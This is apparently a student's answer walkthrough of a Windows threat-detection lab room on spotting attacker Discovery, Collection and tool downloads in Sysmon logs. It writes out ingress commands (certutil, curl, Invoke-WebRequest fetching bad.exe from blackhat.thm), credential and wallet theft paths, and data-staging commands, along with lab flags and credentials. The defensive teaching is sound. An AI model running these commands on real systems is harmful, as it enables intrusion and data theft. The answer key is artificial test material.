# Windows Threat Detection 2

Discover how to detect and analyze the first steps of threat actors after breaching Windows.

## Task 1: Introduction

### 🎯 1. Introduction: What Follows After the Breach?

After breaching a host (`after breaching a host`), threat actors (`threat actors`) face a choice:

* quietly establish a backdoor to maintain long-term access (`maintain long-term access`), or
* take immediate action to achieve their objectives (`take immediate action to achieve their objectives`).

This room covers the second approach and continues your journey in Windows threat detection by exploring what typically follows Initial Access, starting with **Discovery** and **Collection**.

### 🎓 2. Learning Objectives

Throughout the room you will master the following key skills:

* Detecting common Discovery techniques using the Windows Event Log.
* Learning how to trace the origin of an attack by reconstructing a `process tree` (process tree).
* Discovering what data attackers look for and how they `exfiltrate` it.
* Seeing how malicious commands are logged by executing them yourself.

### 📋 3. Prerequisites

Before advancing, you are expected to have the following foundations:

* Recalling the basics of MITRE tactics and Windows logs.
* Having completed the previous room, **Windows Threat Detection 1**.
* Being ready to continue your journey in Windows threat detection.

### 💻 4. Lab Access

Before continuing further, start the lab machine by clicking the `Start Lab Machine` button:

* The `VM` machine will open in split view and will need about 2 minutes to load completely.
* If the `VM` machine is not visible, you can click the `Show Split View` button at the top of the page.
* To successfully complete the room, you need to set up your virtual environment (`Set up your virtual environment`), start the lab machine, and make sure you have the necessary tools and access for the challenges that follow.

#### Credentials and Alternative RDP Access

Alternatively, you can access the `VM` machine from your own machine connected to VPN with the following details:

* **Username:** `Administrator`
* **Password:** `Secure!`
* **IP address:** `MACHINE_IP` (appears once the machine is started)
* **Connection via:** `RDP`

---

### 🧩 6. How to Prepare for Work (SOC, Red Team, and DFIR)

* **Useful check of logs and Sysmon once the VM turns on:**
```powershell
Get-WinEvent -ListLog * | Where-Object { $_.LogName -match "Security|Sysmon|PowerShell" } | Select-Object LogName, IsEnabled, RecordCount | Format-Table -AutoSize

```


*(Verification: the command displays the available Security, Sysmon, and PowerShell logs on the VM machine, their status whether they are enabled, and the number of records.)*
* **SOC / Blue Team perspective:** After Initial Access occurs, attackers often move quickly to Discovery (checking users, privileges, network, host, and files) and Collection (gathering sensitive data/documents before potential exfiltration or further impact). In SOC work, early detection of these steps helps catch the attacker before they complete their mission.
* **Red Team / Pentester perspective:** During simulated attacks (with permission), immediately after entering the system reconnaissance of the environment is done to understand where you are, which accounts and tools exist, and which data has value but every command executed in command line or PowerShell leaves a trace that analysts use to piece together the chain.
* **DFIR perspective:** Reconstruction of the `process tree` (`ParentImage → Image → CommandLine`, with Process ID and timestamps) is a foundation for understanding how one activity led to another for example, whether a discovery command came directly from a malicious process after phishing/RDP or from a legitimate administrative process.

---

## Task 2: Discovery Overview

### 🧠 1. Situational Awareness

After criminals pass through the front door, do they know what is behind it? Most don't, so they start searching the rooms: there might be hidden treasure, or there might be a trap ready to act. The same applies to cyber threat actors (`cyber threat actors`), who need to understand the environment, its value, and security tools that could hinder the attack. This process is mapped to the MITRE **Discovery** tactic.

The attacker connects to the victim during Initial Access and begins Discovery to find out:

* the `host purpose` (host purpose),
* `user privileges` (user privileges), and
* `network settings` (network settings).

### 💻 2. Discovery Commands

The first questions you might ask yourself when waking up from sleep are *"Who am I?"* and *"Where am I?"* The same goes for attackers who may have sent thousands of phishing attachments to all emails they knew, but managed to breach only a few systems they are seeing for the first time. That is why they must discover details about the victim:

| Discovery Purpose | Common CMD / PowerShell Commands |
| --- | --- |
| **Files and Folders** (to discover the host purpose, victim's work, or their interests) | `type <file>`, `Get-Content <file>`, `dir <folder>`, `Get-ChildItem <folder>` |
| **Users and Groups** (to discover who uses the host and with what privileges) | `whoami`, `net user`, `net localgroup`, `query user`, `Get-LocalUser` |
| **System and Apps** (to discover vulnerabilities or data-stealing applications) | `tasklist /v`, `systeminfo`, `wmic product get name,version`, `Get-Service` |
| **Network Settings** (to discover whether the host belongs to a corporate network) | `ipconfig /all`, `netstat -ano`, `netsh advfirewall show allprofiles` |
| **Active Antivirus** (to discover how risky it is to continue the attack without being blocked) | `Get-WmiObject -Namespace "root\SecurityCenter2" -Query "SELECT * FROM AntivirusProduct"` |

### ⚙️ 3. Discovery Process & Control Over the Victim

Recall the phishing attack chain from the previous room:

1. After the attachment starts, it executes basic Discovery commands to identify the victim or even delete itself if a certain antivirus is installed or if the victim is not from the target company or country.
2. Then it `connects back` to the attacker, giving full control over the victim's device.
3. From there, attackers can enter additional Discovery commands if needed.

In the example for control over the victim, a Metasploit console of the attacker is shown receiving a connection from a phishing victim and gaining CMD access to the victim's device.

### ✅ 4. Guidelines for Questions in Task 2

For this task, access the turned-on VM machine and execute the Discovery commands yourself:

1. **Open CMD and type "net user Administrator". Which privileged group does the user belong to?**
* Open CMD (`cmd.exe`) and type:
```dos
net user Administrator

```


*(Verification: in the output you will see the details for the `Administrator` account and the `Local Group Memberships` / `Global Group memberships` line, where the privileged group is listed — in standard Windows that is `Administrators`.)*
* **Answer:** `Administrators`

<img width="1193" height="798" alt="administrators " src="https://github.com/user-attachments/assets/9b523c79-53a6-4162-a861-c26a42d979c4" />

---

2. **Open Event Viewer and try to find your command in Sysmon logs. What is the "Image" field of the net command you just run? (Multiple answer options are accepted)**
* Open Event Viewer (`eventvwr.msc`), go to `Applications and Services Logs → Microsoft → Windows → Sysmon → Operational`, and look for `Event ID 1` (`Process Create`) for the `net user Administrator` command.
* Check the `Image` field for the executed `net` command in 64-bit Windows it is most often `C:\Windows\System32\net.exe` (and if called from a 32-bit process in `SysWOW64`, `C:\Windows\SysWOW64\net.exe` can also be seen).
* **Answer:** `C:\Windows\System32\net.exe`

<img width="1200" height="822" alt="net cmd " src="https://github.com/user-attachments/assets/16400dbe-fd04-4537-bd8f-540640db33c9" />


---

### 🧩 5. Practical Notes (SOC, Red Team, and DFIR)

* **Useful PowerShell command to check `net.exe` in Sysmon (`Event ID 1`) after executing the command:**
```powershell
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 50 |
  Where-Object { $_.Id -eq 1 } |
  ForEach-Object {
    $xml = [xml]$_.ToXml()
    $data = @{}
    foreach ($d in $xml.Event.EventData.Data) { $data[$d.Name] = $d.'#text' }
    if ($data['CommandLine'] -like "*net user*") {
      [PSCustomObject]@{
        Time        = $_.TimeCreated
        ProcessId   = $data['ProcessId']
        Image       = $data['Image']
        ParentImage = $data['ParentImage']
        CommandLine = $data['CommandLine']
        User        = $data['User']
      }
    }
  } | Format-Table -AutoSize

```


*(Verification: the command displays `Time`, `ProcessId`, `Image`, `ParentImage`, `CommandLine`, and `User` for executed `net user` processes logged in Sysmon.)*
* **SOC / Blue Team perspective:** Executing built-in Discovery tools (living-off-the-land / `LOLBins` such as `whoami.exe`, `net.exe`, `net1.exe`, `ipconfig.exe`, `tasklist.exe`, `systeminfo.exe`) by itself is not always malicious, but when it appears right after a suspicious process (`mshta.exe`, `wscript.exe`, `powershell.exe` from a user folder, or an atypical parent after phishing/RDP), that is a strong signal for post-exploitation discovery.
* **Red Team / Pentester perspective:** During simulated tests (with permission), using built-in Windows commands allows quick information gathering without dropping additional scanners to disk but Sysmon (`Event ID 1`) with `Image`, `CommandLine`, and `ParentImage` easily records every command.
* **DFIR perspective:** During investigation of intrusions, the sequence of Discovery commands (user context, local/domain groups, network connections, active processes/services, and AV software) often shows what exactly the attacker was looking for before moving on to data theft, further spread, or destruction.

---

## Task 3: Detecting Discovery

### 💻 1. Discovery via CMD

Reconnaissance via the command line is the most common and simplest method available to attackers. The reason is that it simply uses existing commands like `whoami` or `ipconfig` that are present by default on all Windows machines. Fortunately for defenders, most started commands are logged as new processes, as in the process tree below:

```text
C:\Users\victim\Downloads\invoice.pdf.exe
├── C:\Windows\System32\cmd.exe
│   ├── ipconfig                                 // Displays network settings
│   ├── whoami /priv                             // Displays user privileges
│   ├── dir                                      // Lists the current directory
│   ├── net user                                 // Lists all local users
│   ├── tasklist /v                              // Displays active processes
│   └── wmic computersystem get model            // Queries the laptop model
└── C:\Windows\...\powershell.exe
    ├── Get-Service                              // Lists active services
    └── Get-MpPreference                         // Checks MS Defender settings

```

### 🖥️ 2. Discovery via GUI

In cases where attackers log on to the system interactively such as after an RDP breach they are not limited only to console commands (although they often use them out of habit). With access to the graphical interface, nothing stops them from using the same set of tools as you: `Apps & Programs`, `System Settings`, `Disk Management`, or even `Event Viewer`.

In such a scenario you will not see the typical `whoami` commands, but rather a process tree that looks like this:

```text
C:\Windows\System32\explorer.exe
├── C:\Windows\System32\cmd.exe                                   // The attacker can still use CMD!
│   └── ...
├── C:\Windows\system32\mmc.exe C:\Windows\system32\compmgmt.msc  // Opens Computer Management
├── C:\Windows\system32\control.exe netconnections                // Lists network adapters
├── C:\Windows\ImmersiveControlPanel\SystemSettings.exe [...]     // Accesses the settings panel
├── C:\Windows\system32\notepad.exe C:\...\secrets.txt            // Reads a text file
└── C:\Windows\system32\taskmgr.exe                               // Starts Task Manager

```

### 🔎 3. Detecting Discovery and Process Tree Correlation

The first task when detecting potential Discovery is to find a Discovery command or even better, a sequence of commands executed within a short time period. You will see them as process creation events followed with Sysmon `Event ID 1` or as new lines in the PowerShell history file. There are many Discovery commands, so be prepared to use a search engine if you are not sure what a command means.

Next, it is important to determine where the commands come from. Commands like `ipconfig` are often used by IT departments and legitimate tools, so you don't want to cause panic just because a colleague checked their IP address. For this room, you can build the process tree using Sysmon logs: filter for process creation events (`Event ID 1`) and correlate the `ProcessId` and `ParentProcessId` fields, as in the example for a typical phishing attachment:
`explorer.exe` starts the malware → malware starts `CMD` → `CMD` executes a Discovery command.

### 📂 4. Lab Path and Guidelines for Questions in Task 3

For this task, open the VM machine and execute the phishing attachment sample located at:
`C:\Users\Administrator\Desktop\Practice\Task 3\invoice.pdf.exe`
*(After starting `invoice.pdf.exe`, open Event Viewer → `Applications and Services Logs → Microsoft → Windows → Sysmon → Operational` or search the events with PowerShell to see the full sequence of processes and network connections.)*

1. **Looking at Sysmon logs, what is the first command the invoice.pdf.exe executes?**
* Look for Sysmon `Event ID 1` (`Process Create`) where `ParentImage` ends with `invoice.pdf.exe`. Scroll down through `Event ID 1` and look in `CommandLine` for which command. (`Skrolaj nadolu po Event ID 1 i gledaj vo CommandLine so koja komanda.`)
* See which is the first executed process / command directly launched by `invoice.pdf.exe`.
* **Answer:** `whoami`

<img width="1273" height="823" alt="whoami command" src="https://github.com/user-attachments/assets/1f331ded-75ee-4af2-9e98-bdea91c022fa" />

---

2. **Which command did the malware use to check the presence of MS Defender EDR?**
* Check the later `Event ID 1` process events associated with the malware chain look in `CommandLine` for which command was used to make the check (`gledaj vo CommandLine so koja komanda e napraveno proverka.`).
* **Answer:** `cmd /c "tasklist /v | findstr MsSense.exe || echo No MS Defender EDR`

<img width="1270" height="828" alt="edr defender cmd check" src="https://github.com/user-attachments/assets/264dd9d0-cf9e-42ac-9580-0299cbfdb30a" />

---

3. **To which domain did the malware send the discovered data?**
* Check the events in Sysmon (`Event ID 22` DNS query if enabled) associated with the malware process or its subprocesses.
* **Answer:** *exfil.beecz.cafe*

<img width="1279" height="854" alt="dns Query " src="https://github.com/user-attachments/assets/767499d3-c73c-42a6-81a4-2d0544a48e79" />


---

### 🛠️ 5. Practical Notes and PowerShell Help (SOC, Red Team, and DFIR)

* **Useful PowerShell command for tracking `invoice.pdf.exe` and its processes/network events in Sysmon:**
```powershell
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 150 |
  ForEach-Object {
    $xml = [xml]$_.ToXml()
    $data = @{}
    foreach ($d in $xml.Event.EventData.Data) { $data[$d.Name] = $d.'#text' }
    if ($data['Image'] -like "*invoice.pdf.exe*" -or $data['ParentImage'] -like "*invoice.pdf.exe*") {
      [PSCustomObject]@{
        Time            = $_.TimeCreated
        EventID         = $_.Id
        ProcessId       = $data['ProcessId']
        ParentProcessId = $data['ParentProcessId']
        Image           = $data['Image']
        ParentImage     = $data['ParentImage']
        CommandLine     = $data['CommandLine']
        DestinationHost = $data['DestinationHostname']
        DestinationIp   = $data['DestinationIp']
      }
    }
  } | Format-Table -AutoSize

```


*(Verification: the command displays the records from Sysmon where `invoice.pdf.exe` is `Image` or `ParentImage`, including `ProcessId`, `ParentProcessId`, `CommandLine`, and network destinations if present.)*
* **SOC / Blue Team perspective:** In SOC work, a single Discovery command is rarely enough for high priority, but a cluster of multiple Discovery commands (network, users, privileges, processes, software, AV) in a short window, especially when originating from a user folder (`Downloads`, `Temp`, `AppData`) or a suspicious binary file like `invoice.pdf.exe`, is a strong indicator of an active post-exploitation phase.
* **Red Team / Pentester perspective:** During simulated tests (with permission), attack modules and scripts often execute a series of Discovery commands to assess the host, users, and EDR/AV presence before further action but every new process or WMI call leaves telemetry that can trigger detections if not carefully planned.
* **DFIR perspective:** During forensic reconstruction, always keep the entire sequence of `ProcessId → ParentProcessId` along with timestamps, full `CommandLine` arguments, and any DNS/Network records that clearly shows whether the command was executed automatically by the malware right after starting or manually by an operator after already establishing control.

---

## Task 4: Collection Overview

### 🗝️ 1. Searching Secrets

Continuing with our scenario: what would criminals do after exploring all the rooms in the apartment, finding out who the owner is, what valuables they hide, and what traps are set? They grab the real treasure something that can be sold or is valuable to threat actors (`threat actors`).

This process involves three more MITRE tactics:

* **Collection** (`Collection` gathering data),
* **Credential Access** (`Credential Access` access to credentials), and
* **Exfiltration** (`Exfiltration` exfiltrating data).
*(To keep it simpler in this task, we treat `Credential Access` as part of `Collection`.)*

### 🎯 2. Collection Targets

Targets vary drastically depending on the motives and goals of threat actors:

* Some attackers look for personal information, such as photos or conversations from chat apps.
* Others look for crypto wallets (`crypto wallets`), gaming, or bank accounts.
* Advanced groups simply use the victim to gain access to the corporate network, hoping for full ransomware encryption.

Important note from the text: while most sensitive data is stored as ordinary files, secrets can also be hidden in the `registry` or in `process memory` (`process memory`).

In the example from the text, common Collection targets are listed according to the attacker's goal:

* **Goal: Blackmail Victim** — Photos, chats, browser history:
* `C:\Users\<user>\AppData\Roaming\Signal\*`
* `C:\Users\<user>\AppData\Local\Google\Chrome\User Data\Default\History`


* **Goal: Steal Money** — Web banking sessions, crypto wallets:
* `C:\Users\<user>\AppData\Roaming\Bitcoin\wallet.dat`
* `C:\Users\<user>\AppData\Local\Google\Chrome\User Data\Default\Cookies`


* **Goal: Steal Corporate Data** — SSH credentials, databases:
* `C:\Users\<user>\.ssh\*`
* `C:\Program Files\Microsoft SQL Server\...\DATA\*`



### 🚀 3. Exfiltrating Data

Data collection can be performed automatically via scripts or manually by attackers. With scripts, the whole process usually takes less than a minute, whereas an attacker can take hours to find and review interesting files. However, both methods must ultimately end with **exfiltration** uploading the stolen data to a `controller server` (`controller server`).

Here attackers can be very creative to avoid detection, often:

* exfiltrating stolen data to `DropBox`, `Mega`, `Amazon S3`, or other trusted cloud storage services,
* exfiltrating into well-known code repositories like `GitHub` or messengers like `Telegram`, or
* simply creating a domain that looks trustworthy, like `windows-updates.com`, and sending the data there.

### ✅ 4. Guidelines for Questions in Task 4

For this task, continue on the turned-on VM machine and find the data that would be collected during Collection:

1. **What is the Facebook password that the user saved in Chrome? (Chrome menu > Passwords and autofill > Password Manager)**
* Open Google Chrome on the VM machine, click the menu (three dots top right) → `Passwords and autofill` → `Password Manager`, look for the entry for Facebook, and display/read the saved password.
* It will ask you for the password for `Administrator`type the one from the room given to you in Task 1: `Secure!` (`Ke ti pobara lozinka za Administrator napisi ja od sobata sto ti ja dade vo Task 1 : Secure!`).
* **Answer:** *nsAghv51BBav90!*

<img width="1083" height="833" alt="facebook pass" src="https://github.com/user-attachments/assets/fc7a5204-5d73-415f-ac04-d34d110e9da0" />

---

2. **Which interesting SSH key does the user store on disk? (Start your search from C:\Users\Administrator)**
* Check the files starting from `C:\Users\Administrator\` (especially in `C:\Users\Administrator\.ssh\` and surrounding user directories) to see which SSH key name stands out / is interesting for the target.
* **Answer:** `thm-access-database.key`

<img width="1081" height="827" alt="ssh key admin" src="https://github.com/user-attachments/assets/7df719e3-2dd2-44b4-b4ff-7d394e020980" />

---

3. **What is the secret PDF file explaining TryHackMe's internal network? (Look for the file on the Desktop, Downloads, and Documents)**
* Review the `Desktop`, `Downloads`, and `Documents` folders under `C:\Users\Administrator\` (or the current user) to find the `.pdf` file explaining TryHackMe's internal network.
* **Answer:** `thm-network-diagram-2025.pdf`

<img width="1054" height="825" alt="secret pdf " src="https://github.com/user-attachments/assets/5070a623-dbd2-4721-9f6c-6600ef7282bb" />

---

### 🛠️ 5. Practical Notes and PowerShell Help (SOC, Red Team, and DFIR)

* **Useful PowerShell command for quick searching of SSH files and PDF documents under `C:\Users\Administrator`:**
```powershell
Get-ChildItem -Path "C:\Users\Administrator\.ssh" -Force -ErrorAction SilentlyContinue | Select-Object Name, FullName, Length, LastWriteTime
Get-ChildItem -Path "C:\Users\Administrator\Desktop","C:\Users\Administrator\Downloads","C:\Users\Administrator\Documents" -Filter "*.pdf" -Recurse -ErrorAction SilentlyContinue | Select-Object Name, FullName, Length, LastWriteTime

```


*(Verification: the first command lists the files in `.ssh` if the folder exists, and the second lists all `.pdf` files in `Desktop`, `Downloads`, and `Documents` with full path, size, and last write time.)*
* **SOC / Blue Team perspective:** During Collection activities, watch for processes reading sensitive files or browser profiles (`Chrome\User Data\Default\Login Data`, `Cookies`, `History`), SSH keys (`.ssh`), databases, or mass-packing/archiving files (for example with `7z`, `rar`, `zip`, or `Compress-Archive`) before outbound network connections to cloud / GitHub / Telegram / unusual domains.
* **Red Team / Pentester perspective:** During simulated tests (with permission), the goal is to demonstrate what impact a breach would have (how quickly credentials, keys, or sensitive documentation can be reached) without disrupting system stability with clear documentation of every accessed artifact.
* **DFIR perspective:** In forensic analysis, documenting the exact paths to accessed/copied files, timestamps (`MACB` / `LastWriteTime` / `LastAccessTime`), and any processes or network connections that transferred them outside the host is key for assessing the `scope of compromise` (scope of compromise).

---

## Task 5: Detecting Collection

### 🔍 1. Detecting Collection

Just as with Discovery, attackers can use both command line and graphical interface to browse sensitive files. But during Collection, attackers don't just check the system environment, they look for specific files and folders (like those covered in the previous task).

Therefore, access to these files can be detected by monitoring commands like the following:

| Command Example | Description |
| --- | --- |
| `notepad.exe C:\Users\<user>\Desktop\finances-2025.csv` | Attackers use Notepad to check the contents of an interesting file. |
| `CMD: type debug-logs.txt` / `findstr password > C:\Temp\passwords.txt` | Attackers search for passwords or read logs into a temporary file. |
| `PowerShell: Get-ChildItem C:\Users\<user> -Recurse -Filter *.pdf` | Attackers recursively search for `.pdf` files in the user folder. |
| `PowerShell: copy C:\Users\<user>\AppData\Roaming\Signal C:\Temp\` | Attackers copy chat history from Signal into the `Temp` directory. |
| `PowerShell: Compress-Archive C:\Temp\ C:\Temp\stolen_data.zip` | Attackers archive the collected data, preparing it for exfiltration. |
| `7za.exe a -tzip C:\Temp\stolen_data.zip C:\Temp\*.*` | Alternatively, attackers use existing archiving software like 7-Zip. |

### 📄 2. Collection Examples

During manual data collection or when using scripts, basic commands and processes covered in the previous task are seen.

In a real incident (cited from `thedfirreport.com`), attackers simply used Notepad and Wordpad to open interesting files (such as financial reports), and then used 7-Zip to mass-archive them all at once. All of these actions are easily detected with Sysmon `Event ID 1` (`Process Create`).

### 🦠 3. Data Stealers

Data collection performed by human operators (`human threat actors`) is typical for compromising large networks, where the attacker knows their goal and spends more time searching for data.

However, attacks targeting ordinary personal workstations rarely involve a human operator there collection is performed by a **Data Stealer** (specialized malware for automating collection and exfiltration).

For example, the **Gremlin** data stealer (a single malicious file) steals:

* `VPN` profiles,
* `cryptocurrency wallets` (cryptocurrency wallets),
* `web browser sessions` (web browser sessions),
* data from `Steam`, `Discord`, and `Telegram`,
* and sends `screenshots` (screenshots) of the victim.

Important note from the text: Data Stealers rarely use CMD or PowerShell commands, instead relying on their own `C#` / `native` code. That makes it harder to understand which exact data was accessed or stolen from the process tree alone.

### 📂 4. Lab Path and Guidelines for Questions in Task 5

For this task, start the `stealer.exe` sample located at:
`C:\Users\Administrator\Desktop\Practice\Task 5\stealer.exe`
*(Note: You can start answering the questions as soon as `stealer.exe` is launched. Then open the Sysmon logs in Event Viewer or analyze them with PowerShell.)*

1. **Looking at Sysmon logs, what directory does the stealer create?**
* Check Sysmon `Event ID 1` events generated by `stealer.exe` to find the specific folder/directory it creates in the system for temporary `Temp` storage of the collected data (write the name/path of the directory according to the mask from the question).
* **Answer:** `staging_58f1`

<img width="1283" height="899" alt="mkdir final answ stealer create" src="https://github.com/user-attachments/assets/1e4dfc0e-7f5c-4f41-8c42-d5a6fd1dfc71" />

---

2. **Which three file extensions does the malware search for? (Format: Separate by comma in alphabetic order, e.g. bat, txt)**
* Look through the Sysmon events for creating/accessing files or command arguments executed by the stealer to search for documents. Order the three extensions alphabetically and separate them with a comma and a space (for example `doc, pdf, txt`).
* **Answer:** `docx, pdf, xlsx`

-*docx*

<img width="1276" height="812" alt="docx" src="https://github.com/user-attachments/assets/2557c98e-01e8-450b-8e52-e73c70282611" />

---
-*pdf*

<img width="1275" height="797" alt="pdf" src="https://github.com/user-attachments/assets/a2e3ee81-c9af-465b-bc98-b71d7dbfd4a5" />

---
-*xlsx*

<img width="1265" height="804" alt="xlsx" src="https://github.com/user-attachments/assets/4c66a8b8-988d-4d9d-bdaf-db444441c386" />

---

3. **Which PowerShell cmdlet does the malware use to get clipboard content?**
* Review the Sysmon `Event ID 1` events for `powershell.exe` started by `stealer.exe` (or PowerShell Script Block Logs `Event ID 4104`). Find the built-in PowerShell cmdlet that serves to read the clipboard (for example `Get-Clipboard`).
* I found it with the `Find` tool on the right side, wrote `clip`, and in `CommandLine` saw the cmdlet (`jas go najdov so Find tool od desna strana napisav clip i vo ComandLine go vidov cmdlet`).
* **Answer:** `Get-ClipBoard`

<img width="1286" height="893" alt="get clipboard " src="https://github.com/user-attachments/assets/ac76b222-4be3-4988-8539-ae6745f990d4" />

---

4. **Which domain does the malware exfiltrate the data to?**
* Look through the Sysmon `Event ID 3` (`Network connection`) or `Event ID 22` (`DNS query`) events related to `stealer.exe` to identify the full domain where the collected data is sent.
* **Answer:** `collecteddata-storage-2025.s3.amazonaws.com`

<img width="1279" height="825" alt="dns query collection detection " src="https://github.com/user-attachments/assets/edbd1925-f56b-40e7-9390-7dd97e60b1f2" />


---

### 🛠️ 5. Practical Notes and PowerShell Help (SOC, Red Team, and DFIR)

* **Useful PowerShell script for analyzing `stealer.exe` in Sysmon:**
```powershell
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 200 |
  ForEach-Object {
    $xml = [xml]$_.ToXml()
    $data = @{}
    foreach ($d in $xml.Event.EventData.Data) { $data[$d.Name] = $d.'#text' }
    if ($data['Image'] -like "*stealer.exe*" -or $data['ParentImage'] -like "*stealer.exe*") {
      [PSCustomObject]@{
        Time            = $_.TimeCreated
        EventID         = $_.Id
        Image           = $data['Image']
        TargetFilename  = $data['TargetFilename']
        CommandLine     = $data['CommandLine']
        DestinationHost = $data['DestinationHostname']
        QueryName       = $data['QueryName']
      }
    }
  } | Format-Table -AutoSize

```


*(Verification: the script extracts all events from Sysmon where `stealer.exe` is `Image` or `ParentImage`, displaying created files, executed commands, DNS queries, and network destinations.)*
* **SOC / Blue Team perspective:** When detecting Data Stealers, because they often don't use command line but direct API calls to read files, Sysmon `Event ID 11` (`FileCreate` in temporary folders), Sysmon `Event ID 3` / `22` (`Network Connections` / `DNS Queries` to atypical IPs/domains), and PowerShell Log `Event ID 4104` (for commands like `Get-Clipboard`) are key for visibility into their activities.
* **Red Team / Pentester perspective:** During simulation of stealer functionality in approved exercises, analysis is done on how quickly security controls (`EDR`, `AV`, `Sysmon`) react to access to sensitive profiles (browsers, VPN, Telegram) and use of the operating system clipboard.
* **DFIR perspective:** In DFIR analysis of a Stealer infection, quickly discovering the temporary folder where data was collected and the domain destination allows immediately blocking the C2 channel and assessing which user credentials must be reset right away.

## Task 6: Ingress Tool Transfer

### 🎯 1. What Is Ingress Tool Transfer?

Recall from the previous room how attacks begin: not from a fully functional malware, but from a small phishing attachment or an RDP session without any red team tools. Therefore, in certain phases of an attack, threat actors (`threat actors`) may need to download additional tools to achieve their objectives, for example:

* a script to automate Discovery and find common vulnerabilities, such as Seatbelt;
* a tool to extract saved passwords or operating system credentials, such as Mimikatz;
* a fully functional Remote Access Trojan (RAT), such as Remcos RAT;
* finally, a ransomware binary file to encrypt the system after data has been stolen.

The process of downloading additional malware onto an already breached system is mapped to the MITRE **Ingress Tool Transfer** technique and is used in the majority of intrusions. You have already seen an example where an LNK attachment used PowerShell to download additional malware, but there are many other ways to transfer malware even without PowerShell.

### 🧩 2. Why Not a Single Attachment?

You might wonder why attackers don't simply include everything they need in a single phishing attachment. Reasons can vary, but the most common are:

* bypassing antivirus (`bypass antivirus`) by dividing the malware into multiple parts;
* minimizing exposure of their tools or exploits in case they are caught right at the beginning.

### 🛠️ 3. Common Transfer Methods

The text lists the following methods for Ingress Tool Transfer:

* **Via Certutil:**
```dos
certutil.exe -urlcache -f https://blackhat.thm/bad.exe good.exe

```


* **Via Curl (Windows 10+):**
```dos
curl.exe https://blackhat.thm/bad.exe -o good.exe

```


* **Via PowerShell IWR:**
```powershell
powershell -c "Invoke-WebRequest -Uri 'https://blackhat.thm/bad.exe' -OutFile 'good.exe'"

```


* **Via Graphical Interface:**
* No need to use CMD — simply copy/paste malware via RDP or download it via a web browser (`web browser`).



### 🔎 4. Detecting Tool Transfer

Since every transfer requires a network connection, the best option for detection is to monitor a network connection or DNS query from the suspicious process.

However, keep in mind that attackers often try to evade detection by downloading tools from legitimate services like GitHub, so make sure to analyze:

* which process makes the connection,
* what the destination domain is, and
* which file is being downloaded.

### 🌐 5. Lab Task and Guidelines for Questions in Task 6

To complete this task, start by opening the URL `[http://appsforfree.thm/trojan.exe](http://appsforfree.thm/trojan.exe)` on the VM machine. Open the URL directly in the browser on the VM — there is no need to install additional tools.

> **Note from the task:** If you see a `Connection Refused` error, check whether the URL is correct and whether the scheduled task `WebServer` is active (`running`).

Here are the four steps and questions in Task 6:

1. **Open the Chrome browser on the VM and navigate to the URL. What is the flag in the response?**
* Open Google Chrome on the VM machine, navigate to `[http://appsforfree.thm/trojan.exe](http://appsforfree.thm/trojan.exe)`, and check the flag in the response / returned content.
* **Answer:** `THM{just_use_web_browser}`

<img width="1179" height="684" alt="first flag " src="https://github.com/user-attachments/assets/14c6c947-7f24-458a-9458-f2c599f91f9f" />


---

2. **Next, open CMD and download the file from the same URL using curl.exe. What is the flag in the response?**
* Open CMD and execute:
```dos
curl.exe http://appsforfree.thm/trojan.exe

```


*(or check directly the response / content of the downloaded file)* to extract the flag.
* **Answer:** `THM{curl_is_cool}`

<img width="1168" height="732" alt="curl flag " src="https://github.com/user-attachments/assets/db07d541-5cb6-4825-b05c-6cac742dd7e1" />

---

3. **Continue with the same CMD and URL, but now using certutil.exe. What is the flag in the response?**
* In the same CMD with the same URL, use `certutil.exe`:
```dos
certutil.exe -urlcache -f http://appsforfree.thm/trojan.exe trojan_certutil.exe

```


and check the flag in the response / downloaded file.
* **Answer:** `THM{abusing_certutil}`

<img width="1185" height="830" alt="certutil flag " src="https://github.com/user-attachments/assets/aea021f5-af0e-4107-9f4f-3ad1071e6308" />

---

4. **Finally, download the same file using PowerShell IWR. What is the flag in the response?**
* Use PowerShell `Invoke-WebRequest` (IWR) to download the same file:
```powershell
powershell -c "Invoke-WebRequest -Uri 'http://appsforfree.thm/trojan.exe'"

```


and check the flag in the response / downloaded file.
* **Answer:** `THM{power_of_powershell}`

<img width="1174" height="801" alt="powershell flag " src="https://github.com/user-attachments/assets/46be74d7-e32d-45df-8801-24d7c579a10b" />

---

### 🧩 6. Checking WebServer Task and Notes (SOC, Red Team, and DFIR)

* **Useful PowerShell command to check the status of the WebServer scheduled task and review Sysmon network/DNS logs (Event ID 3 and Event ID 22):**
```powershell
Get-ScheduledTask -TaskName "*WebServer*" -ErrorAction SilentlyContinue | Select-Object TaskName, State
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 100 |
  Where-Object { $_.Id -in 1,3,22 } |
  ForEach-Object {
    $xml = [xml]$_.ToXml()
    $data = @{}
    foreach ($d in $xml.Event.EventData.Data) { $data[$d.Name] = $d.'#text' }
    if ($data['Image'] -match "chrome|curl|certutil|powershell" -or $data['DestinationHostname'] -like "*appsforfree*" -or $data['QueryName'] -like "*appsforfree*") {
      [PSCustomObject]@{
        Time            = $_.TimeCreated
        EventID         = $_.Id
        Image           = $data['Image']
        CommandLine     = $data['CommandLine']
        QueryName       = $data['QueryName']
        DestinationHost = $data['DestinationHostname']
        DestinationIp   = $data['DestinationIp']
      }
    }
  } | Format-Table -AutoSize

```


*(Verification: the command first checks the state of the WebServer task if there is a Connection Refused error, and then displays relevant Sysmon events for chrome.exe, curl.exe, certutil.exe, and powershell.exe toward appsforfree.thm.)*
* **SOC / Blue Team perspective:** During Ingress Tool Transfer, monitor Sysmon `Event ID 22` (`DnsEvent` which name is being resolved), Sysmon `Event ID 3` (`NetworkConnect` — which process, from which path, and to which destination connects), and Sysmon `Event ID 11` (`FileCreate` where the downloaded file is written). When `certutil.exe`, `curl.exe`, `bitsadmin.exe`, or scripted PowerShell calls make external connections from an atypical parent process, that is a strong detection signal.
* **Red Team / Pentester perspective:** During simulated tests (with permission), downloading smaller staged modules in phases helps avoid unnecessary exposure of the full arsenal, but using well-known LOLBins like `certutil.exe` or standard `curl.exe` / `Invoke-WebRequest` calls often triggers detection rules in mature SOC and EDR teams.
* **DFIR perspective:** In forensic analysis, it is important to determine which tool and which process brought the file to the host, when exactly the connection occurred, which domain/IP the file came from, and where it was saved on disk to reconstruct the exact moment the new payload appeared on the system.

---

## Task 7: Conclusion

### 🎉 1. Room Conclusion

